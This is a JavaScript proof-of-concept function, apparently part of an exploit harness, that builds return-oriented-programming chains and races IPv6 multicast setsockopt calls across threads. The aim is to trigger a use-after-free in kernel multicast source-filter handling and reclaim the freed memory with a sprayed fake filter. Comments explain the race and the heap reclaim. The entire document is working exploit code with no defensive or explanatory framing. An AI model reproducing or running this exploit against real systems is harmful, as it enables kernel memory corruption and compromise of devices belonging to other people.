// Spray and victim on SEPARATE sockets so the leave's membership-array
// compaction cannot shift the spray's filter.
// fd5 = spray socket (beef, nsrcs=2 churn).  fd6/8 = victim (dead, nsrcs=128).
// Helper leaves the victim; main's msfA UAFs; spray kss reclaims with fake
// (nsrc=511 -> ENOSPC -> mld_change_state skipped).
function poc_run(){
  const b=Number(native_context.targets.errno_fn)-OFFSETS.lk_errno,t=native_context.targets,w=(a,v)=>write64(a,v);
  const m=(n)=>{const p=malloc(n);for(let i=0;i<n;i++)write8(p+i,0);return p;};
  const rqA=m(20);w(rqA,0x2ff);w(rqA+12,0xadde0000);w(rqA+16,1);
  const rqB=m(20);w(rqB,0x2ff);w(rqB+12,0xefbe0000);w(rqB+16,1);
  const mfA=m(0x98);w(mfA,1);w(mfA+4,1);w(mfA+8,128);w(mfA+0x10,0x1c1c);w(mfA+0x18,0x2ff);w(mfA+0x24,0xadde0000);
  const srcs=m(128*128);w(mfA+0x90,srcs);
  for(let i=0;i<128;i++){const o=srcs+i*128;w(o,0x1c1c);w(o+8,0xb80d0120);w(o+0x14,(0x01000000+i)>>>0);}
  const mfB=m(0x198);w(mfB,1);w(mfB+4,1);w(mfB+8,2);w(mfB+0x10,0x1c1c);w(mfB+0x18,0x2ff);w(mfB+0x24,0xefbe0000);
  const scB=mfB+0x98;w(mfB+0x90,scB);w(scB,0x1c1c);w(scB+128,0x1c1c);w(scB+48,0x1000);w(scB+88,0x1ff);

  const tl=m(0x400),ts=m(0x10);w(tl+0x10,tl+0x200);w(ts,0);w(ts+8,20000000);
  const mkSpray=()=>{
    const st=m(0x800),ct=m(8),pt=m(8);const H=st+0x400;let i=0;
    const e=(x)=>{w(H+i*8,x);i++;};const pr=(g,x)=>{e(g);e(x);};
    pr(t.pop_rax,0x69);pr(t.pop_rdi,5);pr(t.pop_rsi,41);pr(t.pop_rdx,74);pr(t.pop_rcx,mfB);pr(t.pop_r8,0x198);pr(t.pop_r9,0);
    e(t.syscall_wrapper);e(t.pop_rsp);e(H);
    const p=m(0x68);w(p,t.pop_rax);w(p+0x10,st);w(p+0x18,0x400);w(p+0x20,tl);w(p+0x30,ct);w(p+0x38,pt);return p;
  };
  const mkLeave=()=>{
    const st=m(0x800),ct=m(8),pt=m(8);const H=st+0x400;let i=0;
    const e=(x)=>{w(H+i*8,x);i++;};const pr=(g,x)=>{e(g);e(x);};
    for(let k=0;k<8;k++){pr(t.pop_rax,20);pr(t.pop_rdi,0);pr(t.pop_rsi,0);pr(t.pop_rdx,0);pr(t.pop_rcx,0);pr(t.pop_r8,0);pr(t.pop_r9,0);e(t.syscall_wrapper);}
    pr(t.pop_rax,0x69);pr(t.pop_rdi,6);pr(t.pop_rsi,41);pr(t.pop_rdx,13);pr(t.pop_rcx,rqA);pr(t.pop_r8,20);pr(t.pop_r9,0);e(t.syscall_wrapper);
    pr(t.pop_rdi,0);e(b+0x1b6d0);
    const p=m(0x68);w(p,t.pop_rax);w(p+0x10,st);w(p+0x18,0x400);w(p+0x20,tl);w(p+0x30,ct);w(p+0x38,pt);return p;
  };
  const pSpray=mkSpray(),pLeave=mkLeave();
  globalThis.PROBE_OUTPUTS=[{tag:'rqA',addr:rqA,length:20}];
  return [
    {rax:SYSCALL.socket,address:t.syscall_wrapper,args:[28,2,0,0,0,0],tag:'skB'},
    {rax:SYSCALL.setsockopt,address:t.syscall_wrapper,args:[5,41,12,rqB,20,0],tag:'joinB'},
    {rax:SYSCALL.socket,address:t.syscall_wrapper,args:[28,2,0,0,0,0],tag:'skA'},
    {rax:SYSCALL.setsockopt,address:t.syscall_wrapper,args:[6,41,12,rqA,20,0],tag:'joinA'},
    {address:b+0x1d470,args:[pSpray,0x68],tag:'thrSpray'},
    {address:b+0x1d470,args:[pLeave,0x68],tag:'thrLeave'},
    {rax:SYSCALL.setsockopt,address:t.syscall_wrapper,args:[6,41,74,mfA,0x98],tag:'msfA1'},
    {rax:SYSCALL.setsockopt,address:t.syscall_wrapper,args:[6,41,74,mfA,0x98],tag:'msfA2'},
    {rax:SYSCALL.nanosleep,address:t.syscall_wrapper,args:[ts,0,0,0,0,0],tag:'post'},
    {address:native_context.targets.errno_fn,args:[],tag:'errno'}
  ];
}
